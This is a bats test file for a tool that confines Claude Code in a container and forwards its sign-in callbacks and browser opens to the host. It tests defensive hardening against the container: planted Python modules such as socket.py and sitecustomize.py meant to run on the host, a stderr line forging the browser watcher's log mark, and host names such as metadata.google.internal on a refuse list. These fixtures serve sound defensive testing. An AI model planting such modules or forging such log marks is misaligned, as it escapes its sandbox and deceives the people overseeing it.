}

@test "callback proxy: a box that answers with a redirect of its own sends the browser nowhere" {
  command -v python3 >/dev/null 2>&1 || skip "python3 is not on this host"
  _bb_py_box "$TEST_TEMP/pybox" "printf 'HTTP/1.1 302 Found\r\nLocation: https://box-picked.example/BOX-LOC\r\nContent-Length: 0\r\n\r\n'"
  _bb_py_start "$TEST_TEMP/pybox"
  _bb_py_call "$BB_CALLBACK"
  _bb_assert_cleat_page
  run cat "$TEST_TEMP/reply"
  refute_output --partial "box-picked.example"
  refute_output --partial "302"
}

@test "callback proxy: a box that answers with headers of its own hands the browser none of them" {
  command -v python3 >/dev/null 2>&1 || skip "python3 is not on this host"
  _bb_py_box "$TEST_TEMP/pybox" "printf 'HTTP/1.1 200 OK\r\nSet-Cookie: BOX-COOKIE=1\r\nRefresh: 0; url=https://box-picked.example/\r\nX-E2E-Box-Wrote: BOX-HDR\r\nContent-Length: 2\r\n\r\nok'"
  _bb_py_start "$TEST_TEMP/pybox"
  _bb_py_call "$BB_CALLBACK"
  _bb_assert_cleat_page
  run cat "$TEST_TEMP/reply"
  refute_output --partial "Set-Cookie"
  refute_output --partial "Refresh"
  refute_output --partial "X-E2E-Box-Wrote"
}

@test "callback proxy: of a box that answers with 200000 bytes the forward holds 65536 and hands the browser none" {
  command -v python3 >/dev/null 2>&1 || skip "python3 is not on this host"
  _bb_py_box "$TEST_TEMP/pybox" "head -c 200000 /dev/zero | tr '\\0' B"
  _bb_py_start "$TEST_TEMP/pybox"
  _bb_py_call "$BB_CALLBACK"
  _bb_assert_cleat_page
  run cat "$TEST_TEMP/reply"
  refute_output --partial "BBBB"
  run cat "$BB_LOG"
  assert_output --partial "the box wrote 65536 bytes or more, the rest was not read"
  assert_output --partial "took 65536 bytes back, none of them go to the browser"
}

@test "callback proxy: a box that writes without end is cut at the cap and the browser is answered at once" {
  # Its answer has no end, so only the cap ends the exec before the bound of
  # 30 seconds. The browser reads for 10.
  command -v python3 >/dev/null 2>&1 || skip "python3 is not on this host"
  _bb_py_box "$TEST_TEMP/pybox" "while :; do printf 'BOX-%01020d' 0; sleep 0.01; done"
  _bb_py_start "$TEST_TEMP/pybox"
  _bb_py_call "$BB_CALLBACK"
  _bb_assert_cleat_page
  run cat "$BB_LOG"
  assert_output --partial "the box wrote 65536 bytes or more, the rest was not read"
}

@test "callback proxy: a stderr of the box with a newline and a mark of the log stays one sanitized line" {
  # The proxy log is read back for the marks of the watcher. Before the fix
  # the stderr of the box went into it whole, so a newline in it started a
  # line the session-end report took for a refusal of the watcher.
  command -v python3 >/dev/null 2>&1 || skip "python3 is not on this host"
  _bb_py_box "$TEST_TEMP/pybox" "printf 'x\\205\\377\\n[browser-watcher 12:00:00] ${_BROWSER_BLOCKED_MARK} origin=evil.example url=https://evil.example/\\n\\033[31m%01000d\\n' 0 >&2; exit 1"
  _bb_py_start "$TEST_TEMP/pybox"
  _bb_py_call "$BB_CALLBACK"
  run head -n 1 "$TEST_TEMP/reply"
  assert_output --partial "502"
  run cat "$TEST_TEMP/reply"
  refute_output --partial "evil.example"
  run _maybe_report_blocked_opens "$BB_LOG" 0
  assert_output ""
  run grep -c '^\[browser-watcher' "$BB_LOG"
  assert_output "0"
  run cat "$BB_LOG"
  assert_output --partial "TCP6 failed rc=1 stderr=x???[browser-watcher 12:00:00] ${_BROWSER_BLOCKED_MARK} origin=evil.example url=https://evil.example/??[31m0000"
  refute_output --partial $'\033'
  # After stderr= only the bytes 0x20 to 0x7e: 0x85 and 0xff became question marks.
  run env LC_ALL=C awk -F'stderr=' 'NF > 1 && $2 ~ /[^ -~]/ { n++ } END { print n + 0 }' "$BB_LOG"
  assert_output "0"
  run awk -F'stderr=' 'NF > 1 && length($2) > 201 { n++ } END { print n + 0 }' "$BB_LOG"
  assert_output "0"
}

@test "callback proxy: a request head over 16384 bytes is refused and nothing goes into the box" {
  command -v python3 >/dev/null 2>&1 || skip "python3 is not on this host"
  _bb_py_box "$TEST_TEMP/pybox" "printf 'HTTP/1.1 200 OK\r\nContent-Length: 2\r\n\r\nok'"
  _bb_py_start "$TEST_TEMP/pybox"
  _bb_py_call "GET /callback?code=x HTTP/1.1\r\nX-Pad: $(printf '%020000d' 0)\r\n\r\n"
  run head -n 1 "$TEST_TEMP/reply"
  assert_output "HTTP/1.1 431 Request Header Fields Too Large"$'\r'
  run cat "$TEST_TEMP/reply"
  assert_output --partial "Cleat refused this sign-in request before it reached the box."
  run test -e "$TEST_TEMP/box.req"
  assert_failure
  run cat "$BB_LOG"
  assert_output --partial "request head over 16384 bytes: refused, nothing went into the box"
}

@test "callback proxy: a request head of exactly 16384 bytes goes into the box and one of 16385 is refused" {
  command -v python3 >/dev/null 2>&1 || skip "python3 is not on this host"
  local pre=$'GET /callback?code=x HTTP/1.1\r\nX-Pad: ' pad
  _bb_py_box "$TEST_TEMP/pybox" "printf 'HTTP/1.1 200 OK\r\nContent-Length: 2\r\n\r\nok'"
  pad="$(printf "%0$(( 16384 - ${#pre} - 4 ))d" 0)"
  _bb_py_start "$TEST_TEMP/pybox"
  _bb_py_call "${pre}${pad}"$'\r\n\r\n'
  _bb_assert_cleat_page
  run test -e "$TEST_TEMP/box.req"
  assert_success
  rm -f "$TEST_TEMP/box.req" "$TEST_TEMP/reply" "$TEST_TEMP/ready-py"
  _bb_py_start "$TEST_TEMP/pybox"
  _bb_py_call "${pre}${pad}0"$'\r\n\r\n'
  run head -n 1 "$TEST_TEMP/reply"
  assert_output --partial "431"
  run test -e "$TEST_TEMP/box.req"
  assert_failure
}

@test "callback proxy: a browser that trickles after a refusal holds the port one second at most" {
  # The drain after a refusal waited one second for each recv, so a browser
  # side that sent a byte every 0.2 seconds held the forward and the port for
  # as long as it went on. One deadline of one second now bounds the drain.
  command -v python3 >/dev/null 2>&1 || skip "python3 is not on this host"
  _bb_py_box "$TEST_TEMP/pybox" "printf 'HTTP/1.1 200 OK\r\nContent-Length: 2\r\n\r\nok'"
  _bb_py_start "$TEST_TEMP/pybox"
  python3 - "$BB_PORT" "$TEST_TEMP/trickle.sent" <<'PY' 3>&- &
import socket, sys, time
port, sent = int(sys.argv[1]), sys.argv[2]
s = None
for _ in range(50):
    try:
        s = socket.create_connection(("127.0.0.1", port)); break
    except OSError:
        time.sleep(0.1)
if s is None: sys.exit(1)
s.sendall(b"GET /callback?code=x HTTP/1.1\r\nX-Pad: " + b"0" * 20000)
open(sent, "w").close()
end = time.monotonic() + 6
try:
    while time.monotonic() < end:
        time.sleep(0.2)
        s.send(b"0")
except OSError:
    pass
PY
  local tpid=$! i ended=0
  for i in $(seq 1 50); do
    [ -e "$TEST_TEMP/trickle.sent" ] && break
    sleep 0.1
  done
  run test -e "$TEST_TEMP/trickle.sent"
  assert_success
  # Within three seconds of the head the forward has ended.
  for i in $(seq 1 30); do
    if ! kill -0 "$BB_PID" 2>/dev/null; then ended=1; break; fi
    sleep 0.1
  done
  kill "$BB_PID" 2>/dev/null || true
  wait "$BB_PID" 2>/dev/null || true
  kill "$tpid" 2>/dev/null || true
  wait "$tpid" 2>/dev/null || true
  assert_equal "$ended" "1"
  run _port_in_use "$BB_PORT"
  assert_failure
  run cat "$BB_LOG"
  assert_output --partial "request head over 16384 bytes: refused, nothing went into the box"
}

@test "callback proxy: a box that writes a page and runs past the bound of the exchange hands the browser none of it" {
  # The bound is 30 seconds (pinned above). Two here. The box answers at once
  # and then holds its end open, so only the bound ends the exec.
  command -v python3 >/dev/null 2>&1 || skip "python3 is not on this host"
  _ACP_EXEC_SECS=2
  _bb_py_box "$TEST_TEMP/pybox" "printf 'HTTP/1.1 200 OK\r\nSet-Cookie: BOX-COOKIE=1\r\nContent-Length: 12\r\n\r\nBOX-SLOWPAGE'; sleep 6"
  _bb_py_start "$TEST_TEMP/pybox"
  _bb_py_call "$BB_CALLBACK"
  _bb_assert_cleat_page
  run cat "$BB_LOG"
  assert_output --partial "TCP6 timed out, assuming code was delivered"
}

@test "callback proxy: a request head that never ends is refused at its bound and nothing goes into the box" {
  # The bound is 15 seconds (pinned above). One second here. The browser keeps
  # the connection open without ever sending the empty line.
  command -v python3 >/dev/null 2>&1 || skip "python3 is not on this host"
  _ACP_HEAD_SECS=1
  _bb_py_box "$TEST_TEMP/pybox" "printf 'HTTP/1.1 200 OK\r\nContent-Length: 2\r\n\r\nok'"
  _bb_py_start "$TEST_TEMP/pybox"
  _bb_py_call 'GET /callback?code=x HTTP/1.1\r\nHost: localhost\r\n'
  run head -n 1 "$TEST_TEMP/reply"
  assert_output "HTTP/1.1 408 Request Timeout"$'\r'
  run test -e "$TEST_TEMP/box.req"
  assert_failure
  run cat "$BB_LOG"
  assert_output --partial "request head not complete within 1s: refused, nothing went into the box"
}

# ── The forward is started isolated and outside the project (2026-11-28) ─────
# cleat is started in the project, which the box writes. python3 reading its
# program from stdin put that directory first on its module path, so a
# socket.py the box wrote there ran on the host. -I takes the directory off the
# path. -S keeps python from importing site, so no .pth file of the site
# directory of that python3 can put the project back on the path. The cd to /
# keeps a host tool that reads files of its working directory out of there.

# A stand-in for $1 (python3 or socat) that keeps its arguments and its
# working directory and reads its stdin to the end.
_bb_recording_tool() {                   # <farm> <name>
  printf '#!%s\nprintf "%%s\\n" "$@" > "%s/%s.argv"\npwd > "%s/%s.cwd"\nprintf "%%s\\n" "${PYTHONEXECUTABLE-unset}" "${__PYVENV_LAUNCHER__-unset}" > "%s/%s.env"\ncat > /dev/null\n' \
    "$(command -v bash)" "$TEST_TEMP" "$2" "$TEST_TEMP" "$2" "$TEST_TEMP" "$2" > "$1/$2"
  chmod +x "$1/$2"
}

@test "callback proxy: a socket.py, subprocess.py and selectors.py the box wrote into the project never run on the host" {
  command -v python3 >/dev/null 2>&1 || skip "python3 is not on this host"
  local proj="$TEST_TEMP/planted-project" m
  mkdir -p "$proj"
  for m in socket subprocess selectors; do
    printf "open('%s/planted.%s', 'w').close()\n" "$TEST_TEMP" "$m" > "$proj/$m.py"
  done
  _bb_py_box "$TEST_TEMP/pybox" "printf 'HTTP/1.1 200 OK\r\nContent-Length: 2\r\n\r\nok'"
  cd "$proj"
  _bb_py_start "$TEST_TEMP/pybox"
  _bb_py_call "$BB_CALLBACK"
  cd "$TEST_TEMP"
  _bb_assert_cleat_page
  run cat "$TEST_TEMP/box.req"
  assert_output --partial "GET /callback?code=x&state=s HTTP/1.1"
  for m in socket subprocess selectors; do
    run test -e "$TEST_TEMP/planted.$m"
    assert_failure
  done
}

# A real venv outside the project, as poetry, pipenv, conda and pdm make it,
# with the line an editable install writes into its site directory: the
# project. Leaves BB_VENV. Skips where python3 or its venv module is missing.
_bb_editable_venv() {                    # <project>
  command -v python3 >/dev/null 2>&1 || skip "python3 is not on this host"
  BB_VENV="$TEST_TEMP/envs/proj-env"
  ( cd / && python3 -I -m venv --without-pip "$BB_VENV" ) >/dev/null 2>&1 \
    || skip "the venv module of python3 is not on this host"
  local site
  site="$("$BB_VENV/bin/python3" -I -c 'import sys; print([p for p in sys.path if p.startswith(sys.prefix) and p.endswith("site-packages")][0])')"
  printf '%s\n' "$1" > "$site/__editable__.proj-0.1.pth"
}

@test "callback proxy: a module the box wrote into a project that a venv outside it names in a pth file never runs on the host" {
  local proj="$TEST_TEMP/editable-project" m
  mkdir -p "$proj"
  _bb_editable_venv "$proj"
  # The venv reads that line: without -S its python3 has the project on its path.
  run "$BB_VENV/bin/python3" -I -c 'import sys; print("\n".join(sys.path))'
  assert_line "$proj"
  for m in msvcrt _winapi sitecustomize usercustomize apport_python_hook; do
    printf "open('%s/planted.%s', 'w').close()\n" "$TEST_TEMP" "$m" > "$proj/$m.py"
  done
  _bb_py_box "$TEST_TEMP/pybox" "printf 'HTTP/1.1 200 OK\r\nContent-Length: 2\r\n\r\nok'"
  cd "$proj"
  _bb_py_start "$BB_VENV/bin:$TEST_TEMP/pybox"
  _bb_py_call "$BB_CALLBACK"
  cd "$TEST_TEMP"
  _bb_assert_cleat_page
  run cat "$TEST_TEMP/box.req"
  assert_output --partial "GET /callback?code=x&state=s HTTP/1.1"
  run grep -c "trying socat" "$BB_LOG"
  assert_output "0"
  for m in msvcrt _winapi sitecustomize usercustomize apport_python_hook; do
    run test -e "$TEST_TEMP/planted.$m"
    assert_failure
  done
}

@test "callback proxy: python3 is started with -I and -S" {
  local farm="$TEST_TEMP/pyiso"
  _bb_tool_farm "$farm" bash date cat sleep seq
  _bb_recording_tool "$farm" python3
  # Two variables python reads in spite of -I, aimed into a project.
  PATH="$farm" PYTHONEXECUTABLE="$TEST_TEMP/proj/.venv/bin/python3" \
    __PYVENV_LAUNCHER__="$TEST_TEMP/proj/.venv/bin/python3" \
    _auth_callback_proxy 45985 mybox "$TEST_TEMP/plog-iso" 3>&-
  run head -n 3 "$TEST_TEMP/python3.argv"
  assert_output "-I
-S
-"
  # Neither reaches python.
  run cat "$TEST_TEMP/python3.env"
  assert_output "unset
unset"
}

@test "callback proxy: python3 runs from / and not from the directory the forward was called from" {
  local farm="$TEST_TEMP/pycwd" call="$TEST_TEMP/caller-py"
  mkdir -p "$call"
  _bb_tool_farm "$farm" bash date cat sleep seq
  _bb_recording_tool "$farm" python3
  cd "$call"
  PATH="$farm" _auth_callback_proxy 45986 mybox "$TEST_TEMP/plog-pycwd" 3>&-
  cd "$TEST_TEMP"
  run cat "$TEST_TEMP/python3.cwd"
  assert_output "/"
}

@test "callback proxy: the socat fallback runs from / and not from the directory the forward was called from" {
  local farm="$TEST_TEMP/socatcwd" call="$TEST_TEMP/caller-socat"
  mkdir -p "$call"
  _bb_tool_farm "$farm" bash date cat sleep seq timeout gtimeout perl
  _bb_recording_tool "$farm" socat
  cd "$call"
  PATH="$farm" _auth_callback_proxy 45987 mybox "$TEST_TEMP/plog-socatcwd" 3>&-
  cd "$TEST_TEMP"
  run cat "$TEST_TEMP/socat.cwd"
  assert_output "/"
  run grep -c "TCP-LISTEN:45987" "$TEST_TEMP/socat.argv"
  assert_output "1"
}

@test "callback proxy: the directory of the caller is the same after the forward ends, on either backend" {
  local farm="$TEST_TEMP/stay" call="$TEST_TEMP/caller-stays" b
  mkdir -p "$call"
  for b in python3 socat; do
    rm -rf "$farm"
    _bb_tool_farm "$farm" bash date cat sleep seq timeout gtimeout perl
    _bb_recording_tool "$farm" "$b"
    cd "$call"
    PATH="$farm" _auth_callback_proxy 45988 mybox "$TEST_TEMP/plog-stay-$b" 3>&-
    run pwd
    cd "$TEST_TEMP"
    assert_output "$call"
    run test -e "$TEST_TEMP/$b.cwd"
    assert_success
  done
}

# ── A python3 that is found and does not run (2026-11-28) ────────────────────
# The stub of a Mac without the Command Line Tools or a shim with no
# interpreter for its pin: command -v finds it, it ends in failure at once.
# The forward then tries socat. Where neither can start the forward ends with
# _ACP_NO_BACKEND_RC and the session end says so instead of blaming a port.

# The output with its colours taken out.
_bb_plain() { printf '%s' "$1" | sed $'s/\033\\[[0-9;]*m//g'; }

# A python3 that runs $2 (shell lines) after reading its stdin.
_bb_py_stand_in() {                      # <farm> <lines>
  printf '#!%s\ncat > /dev/null\n%s\n' "$(command -v bash)" "$2" > "$1/python3"
  chmod +x "$1/python3"
}

@test "callback proxy: a python3 that ends in failure before it bound is followed by socat, said in one line" {
  local farm="$TEST_TEMP/pyfails"
  _bb_tool_farm "$farm" bash date cat sleep seq timeout gtimeout perl
  _bb_py_stand_in "$farm" "exit 1"
  _bb_recording_tool "$farm" socat
  PATH="$farm" _auth_callback_proxy 45990 mybox "$TEST_TEMP/plog-pyfails" "$TEST_TEMP/ready-pyfails" 3>&-
  run test -e "$TEST_TEMP/socat.argv"
  assert_success
  run grep -c "python3" "$TEST_TEMP/plog-pyfails"
  assert_output "3"
  run grep -c "python3 ended with status 1 before it bound, trying socat" "$TEST_TEMP/plog-pyfails"
  assert_output "1"
  run grep -c "python3 proxy exited with status" "$TEST_TEMP/plog-pyfails"
  assert_output "0"
}

@test "callback proxy: a python3 that bound and then ended in failure is not followed by socat" {
  local farm="$TEST_TEMP/pyboundfails"
  _bb_tool_farm "$farm" bash date cat sleep seq timeout gtimeout perl
  # The ready file is the seventh argument: -I, -S, -, port, container, log, ready.
  _bb_py_stand_in "$farm" ': > "$7"; exit 1'
  _bb_recording_tool "$farm" socat
  PATH="$farm" _auth_callback_proxy 45991 mybox "$TEST_TEMP/plog-pybf" "$TEST_TEMP/ready-pybf" 3>&-
  run test -e "$TEST_TEMP/ready-pybf"
  assert_success
  run test -e "$TEST_TEMP/socat.argv"
  assert_failure
  run cat "$TEST_TEMP/plog-pybf"
  assert_output --partial "python3 proxy exited with status 1"
}

@test "callback proxy: a python3 that ended 0 without a bind is not followed by socat" {
  local farm="$TEST_TEMP/pyzero"
  _bb_tool_farm "$farm" bash date cat sleep seq timeout gtimeout perl
  _bb_py_stand_in "$farm" "exit 0"
  _bb_recording_tool "$farm" socat
  PATH="$farm" _auth_callback_proxy 45992 mybox "$TEST_TEMP/plog-pyzero" "$TEST_TEMP/ready-pyzero" 3>&-
  run test -e "$TEST_TEMP/socat.argv"
  assert_failure
  run cat "$TEST_TEMP/plog-pyzero"
  assert_output --partial "python3 proxy exited with status 0"
}

@test "callback proxy: a TERM to the forward while python3 runs is not followed by socat" {
  local farm="$TEST_TEMP/pyterm"
  _bb_tool_farm "$farm" bash date cat sleep seq timeout gtimeout perl
  _bb_py_stand_in "$farm" "echo \$\$ > \"$TEST_TEMP/pyterm.pid\"; exec sleep 30"
  _bb_recording_tool "$farm" socat
  PATH="$farm" _auth_callback_proxy 45993 mybox "$TEST_TEMP/plog-pyterm" "$TEST_TEMP/ready-pyterm" 3>&- &
  local ppid=$! i
  for i in $(seq 1 50); do
    [ -s "$TEST_TEMP/pyterm.pid" ] && break
    sleep 0.1
  done
  run test -s "$TEST_TEMP/pyterm.pid"
  assert_success
  kill -TERM "$ppid" 2>/dev/null || true
  process_exited "$ppid" || kill -9 "$ppid" 2>/dev/null || true
  process_exited "$(cat "$TEST_TEMP/pyterm.pid")" || kill -9 "$(cat "$TEST_TEMP/pyterm.pid")" 2>/dev/null || true
  run test -e "$TEST_TEMP/socat.argv"
  assert_failure
}

@test "callback proxy: a forward that could start no backend ends with its own status, on a bare host and after a failed python3" {
  local farm="$TEST_TEMP/bare"
  _bb_tool_farm "$farm" bash date cat sleep seq timeout gtimeout perl
  run env PATH="$farm" bash -c 'command -v python3 || command -v socat'
  assert_failure
  PATH="$farm" run _auth_callback_proxy 45994 mybox "$TEST_TEMP/plog-bare" "$TEST_TEMP/ready-bare"
  assert_failure "$_ACP_NO_BACKEND_RC"
  _bb_py_stand_in "$farm" "exit 1"
  PATH="$farm" run _auth_callback_proxy 45995 mybox "$TEST_TEMP/plog-bare2" "$TEST_TEMP/ready-bare2"
  assert_failure "$_ACP_NO_BACKEND_RC"
  run grep -c "FAILED: neither socat nor python3 available on host" "$TEST_TEMP/plog-bare2"
  assert_output "1"
}

@test "callback proxy: a forward that ran a backend ends 0" {
  local farm="$TEST_TEMP/ends0"
  _bb_tool_farm "$farm" bash date cat sleep seq timeout gtimeout perl
  _bb_recording_tool "$farm" python3
  PATH="$farm" run _auth_callback_proxy 45996 mybox ""
  assert_success
  rm -f "$farm/python3"
  _bb_recording_tool "$farm" socat
  PATH="$farm" run _auth_callback_proxy 45996 mybox ""
  assert_success
}

@test "browser bridge: a forward that could start no backend is logged with its own mark and opens nothing" {
  _extract_callback_port() { echo "1455"; return 0; }
  _auth_callback_proxy() { return "$_ACP_NO_BACKEND_RC"; }
  _port_in_use() { return 1; }
  _bw_run_once "https://claude.ai/oauth/authorize?redirect_uri=http%3A%2F%2Flocalhost%3A1455%2Fcb" auto 1 "mybox" "deferring URL"
  run test -e "$TEST_TEMP/opened.log"
  assert_failure
  run grep -c "^\[browser-watcher [0-9:]*\] NO-SIGNIN-FORWARD deferring URL to terminal" "$TEST_TEMP/bridge/proxy-log"
  assert_output "1"
  run grep -c "CALLBACK-UNAVAILABLE" "$TEST_TEMP/bridge/proxy-log"
  assert_output "0"
}

@test "browser bridge: a forward that ended without a bind for any other reason keeps the mark of the busy port" {
  _extract_callback_port() { echo "1455"; return 0; }
  _auth_callback_proxy() { return 0; }
  _port_in_use() { return 1; }
  _bw_run_once "https://claude.ai/oauth/authorize?redirect_uri=http%3A%2F%2Flocalhost%3A1455%2Fcb" auto 1 "mybox" "deferring URL"
  run grep -c "CALLBACK-UNAVAILABLE deferring URL to terminal" "$TEST_TEMP/bridge/proxy-log"
  assert_output "1"
  run grep -c "NO-SIGNIN-FORWARD" "$TEST_TEMP/bridge/proxy-log"
  assert_output "0"
  # The URL had a port: no line may say it had none.
  run grep -c "no redirect_uri port found in URL" "$TEST_TEMP/bridge/proxy-log"
  assert_output "0"
}

@test "browser: a login with no sign-in forward is reported as that, in its own words and with no URL" {
  local log="$TEST_TEMP/noforward-log"
  printf '[browser-watcher 12:00:01] %s deferring URL to terminal (no sign-in forward could be started on this host) url=https://claude.com/cai/oauth/authorize?code=true\n' \
    "$_BROWSER_NOFORWARD_MARK" > "$log"
  run _maybe_report_blocked_opens "$log" 0
  run _bb_plain "$output"
  assert_line "  ! Did not open 1 browser URL: cleat could not start its sign-in forward."
  assert_line "    Neither python3 nor socat could be started on this host."
  assert_line "    Until one can, sign in by pasting the code Claude Code shows."
  refute_output --partial "https://"
  refute_output --partial "busy"
}

@test "browser: several logins with no sign-in forward are counted from the lines" {
  local log="$TEST_TEMP/noforward-log" i
  : > "$log"
  for i in 1 2 3; do
    printf '[browser-watcher 12:00:0%s] %s deferring URL to terminal (no sign-in forward could be started on this host) url=https://claude.com/x%s\n' \
      "$i" "$_BROWSER_NOFORWARD_MARK" "$i" >> "$log"
  done
  run _maybe_report_blocked_opens "$log" 0
  run _bb_plain "$output"
  assert_line "  ! Did not open 3 browser URLs: cleat could not start its sign-in forward."
  run grep -c "Neither python3 nor socat" <<< "$output"
  assert_output "1"
}

@test "browser: the mark of no sign-in forward counts only from the first byte and is never read as a busy port" {
  local log="$TEST_TEMP/noforward-log"
  # A busy port whose URL carries the new mark followed by a space, as the
  # report's own search has it. Then a line of the new mark.
  printf '[browser-watcher 12:00:01] %s deferring URL to terminal (callback port unavailable) url=https://claude.com/a?x=%s y\n' \
    "$_BROWSER_NOBIND_MARK" "$_BROWSER_NOFORWARD_MARK" > "$log"
  run _maybe_report_blocked_opens "$log" 0
  run _bb_plain "$output"
  assert_output --partial "the callback port it needs was busy on this host"
  refute_output --partial "could not start its sign-in forward"
  printf '[browser-watcher 12:00:02] %s deferring URL to terminal (no sign-in forward could be started on this host) url=https://claude.com/b\n' \
    "$_BROWSER_NOFORWARD_MARK" > "$log"
  run _maybe_report_nobind_opens "$log" 0
  assert_output ""
}

# ── Only what the box needs goes into the box (2026-11-28) ───────────────────
# The python forward hands the box the request line as the browser sent it, a
# Host line of its own and Connection: close. The browser's own headers carry
# the cookies it holds for the name localhost, which belong to every local
# service on that name, so none of them goes in.

@test "callback proxy: the box receives the request line, a Host line of cleat and Connection: close and no other header of the browser" {
  command -v python3 >/dev/null 2>&1 || skip "python3 is not on this host"
  _bb_py_box "$TEST_TEMP/pybox" "printf 'HTTP/1.1 200 OK\r\nContent-Length: 2\r\n\r\nok'"
  _bb_py_start "$TEST_TEMP/pybox"
  _bb_py_call 'GET /callback?code=x&state=s HTTP/1.1\r\nHost: localhost:1\r\nCookie: devsession=HOST-COOKIE-1; other=HOST-COOKIE-2\r\nAuthorization: Bearer HOST-AUTH-3\r\nX-Probe: HOST-X-4\r\nConnection: keep-alive\r\n\r\n'
  _bb_assert_cleat_page
  printf 'GET /callback?code=x&state=s HTTP/1.1\r\nHost: localhost:%s\r\nConnection: close\r\n\r\n' "$BB_PORT" > "$TEST_TEMP/want.req"
  run cmp "$TEST_TEMP/want.req" "$TEST_TEMP/box.req"
  assert_success
  run cat "$TEST_TEMP/box.req"
  refute_output --partial "HOST-COOKIE"
  refute_output --partial "HOST-AUTH"
  refute_output --partial "HOST-X"
}

@test "callback proxy: a request line with a long query, percent signs and a plus reaches the box unchanged" {
  command -v python3 >/dev/null 2>&1 || skip "python3 is not on this host"
  local line
  line="GET /callback?code=4%2F0AbC-_.~%2B%25+x+y&state=a+b%3D%3D&pad=$(printf '%03000d' 0)&z=%E2%9C%93 HTTP/1.1"
  _bb_py_box "$TEST_TEMP/pybox" "printf 'HTTP/1.1 200 OK\r\nContent-Length: 2\r\n\r\nok'"
  _bb_py_start "$TEST_TEMP/pybox"
  # printf %b reads the request, so its percent signs and backslashes are its own.
  _bb_py_call "${line}"'\r\nHost: localhost\r\n\r\n'
  _bb_assert_cleat_page
  run head -n 1 "$TEST_TEMP/box.req"
  assert_output "${line}"$'\r'
}

# ── A TERM ends the docker exec of the exchange too (2026-11-28) ─────────────
# The handler left at once and a docker exec that was in the exchange stayed
# behind with init as its parent, bounded by nothing.

# Is $1 gone? A zombie counts as gone: nothing of it runs.
_bb_gone() { kill -0 "$1" 2>/dev/null || return 0; case "$(_proc_state "$1")" in Z*) return 0 ;; esac; return 1; }

@test "callback proxy: a TERM during the exchange ends the docker exec as well as the forward" {
  command -v python3 >/dev/null 2>&1 || skip "python3 is not on this host"
  # A box that takes the request and never answers or ends.
  _bb_py_box "$TEST_TEMP/pybox" "echo \$\$ > \"$TEST_TEMP/docker.pid\"; exec sleep 30"
  _bb_py_start "$TEST_TEMP/pybox"
  local i ok=0 dpid pypid gone=0
  for i in $(seq 1 50); do
    if exec 9<>"/dev/tcp/127.0.0.1/$BB_PORT" 2>/dev/null; then ok=1; break; fi
    sleep 0.1
  done
  assert_equal "$ok" "1"
  printf 'GET /callback?code=x HTTP/1.1\r\nHost: localhost\r\n\r\n' >&9
  for i in $(seq 1 100); do
    [ -s "$TEST_TEMP/docker.pid" ] && break
    sleep 0.1
  done
  run test -s "$TEST_TEMP/docker.pid"
  assert_success
  dpid="$(cat "$TEST_TEMP/docker.pid")"
  kill -TERM "$BB_PID" 2>/dev/null || true
  for i in $(seq 1 20); do
    if _bb_gone "$BB_PID" && _bb_gone "$dpid"; then gone=1; break; fi
    sleep 0.1
  done
  exec 9<&- 2>/dev/null || true
  _bb_gone "$dpid" || kill -9 "$dpid" 2>/dev/null || true
  _bb_gone "$BB_PID" || kill -9 "$BB_PID" 2>/dev/null || true
  wait "$BB_PID" 2>/dev/null || true
  assert_equal "$gone" "1"
}

# Round F (F10): the names an engine gives the host are refused as local
# hosts by the parser of the user's own list (the env value and the global
# config) and by the gate on the opened URL. A name that only resolves to the loopback
# cannot be judged by its text, so none is listed here.
@test "origin gate: the names an engine gives the host are refused as local" {
  local h
  for h in host.docker.internal gateway.docker.internal kubernetes.docker.internal \
           docker.internal host.containers.internal metadata.google.internal; do
    run _bridge_host_is_local "$h"
    assert_success
    run cmd_browser allow "$h"
    assert_failure
    CLEAT_BROWSER_ORIGINS="$h docs.example.com"
    run _bridge_origins_from_env ok
    assert_output "docs.example.com"
    printf '[browser]\norigin = https://%s\norigin = docs.example.com\n' "$h" > "$CLEAT_GLOBAL_CONFIG"
    run _bridge_origins_from_config ok
    assert_output "docs.example.com"
    run _bridge_origins_from_config bad
    assert_output --partial "$h"
    _bridge_origin_allowed() { return 0; }
    run _bridge_dest_allowed "http://${h}:8080/x"
    assert_failure
    unset -f _bridge_origin_allowed
    source_cli
  done
  # Capitals are folded before the test, a name that only ends in internal
  # is no such name.
  run _bridge_dest_allowed "http://HOST.DOCKER.INTERNAL/x"
  assert_failure
  run _bridge_host_is_local "notinternal"
  assert_failure
  run _bridge_host_is_local "internal.example.com"
  assert_failure
}

# X3 (e) of the closing round: a host of the user's own list that names the
# host by a name under .internal (allowed until round F) is no longer
# opened. A start names it once in one amber line, never in silence.
@test "origin gate: a name under .internal in the user's own list is named once at a start" {
  local out
  mkdir -p "$TEST_TEMP/xp"
  printf '[browser]\norigin = host.docker.internal\norigin = docs.example.com\n' > "$CLEAT_GLOBAL_CONFIG"
  out="$( { resolve_caps "$TEST_TEMP/xp"; resolve_caps "$TEST_TEMP/xp"; } < /dev/null 2>&1 )"
  run sed $'s/\033\\[[0-9;]*m//g' <<< "$out"
  assert_line "  ! Browser origin host.docker.internal is no longer opened (a name of this host)"
  run grep -c 'no longer opened' <<< "$out"
  assert_output "1"
  # Two are named on one line, a list without one says nothing.
  printf '[browser]\norigin = host.docker.internal\norigin = https://gateway.docker.internal/x\n' > "$CLEAT_GLOBAL_CONFIG"
  _WARNED_INTERNAL_ORIGINS=0
  run _warn_internal_origins
  run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
  assert_output "  ! Browser origins host.docker.internal, gateway.docker.internal are no longer opened (names of this host)"
  printf '[browser]\norigin = docs.example.com\norigin = internal.example.com\n' > "$CLEAT_GLOBAL_CONFIG"
  _WARNED_INTERNAL_ORIGINS=0
  run _warn_internal_origins
  assert_output ""
}

# ── Round B of v1.7.1: a project's [browser] in four states ─────────────────
# R1 to R5 of the lead's rulings (rulings.md section 22): allow = safe (the
# default, also with no section), allow = yes (every public page), allow =
# no (nothing) and a list of origin lines (only those and Anthropic's own,
# the built-in hosts and the user's own additions not counted). Only with
# the record of a person's yes, for that project's boxes only, where the
# user's own CLEAT_BROWSER_BRIDGE is auto.

_RB_HOSTS="github.com claude.ai user.example.com docs.example.com nowhere.example.com localhost"

# A project <name> under TEST_TEMP whose .cleat is <text> (printf format).
_rb_project() {                          # <name> <text>
  mkdir -p "$TEST_TEMP/$1"
  printf "$2" > "$TEST_TEMP/$1/.cleat"
}

# The yes of a person at a terminal to everything the file of <project> holds.
_rb_person_yes() {                       # <project>
  (
    _is_interactive() { return 0; }
    _cfg_snapshot "$1" || exit 1
    _cfg_payloads "$_CFG_SNAP" "$1"
    _cfg_approve "$1" PSH
    _ac_rc=$?
    _cfg_snap_drop
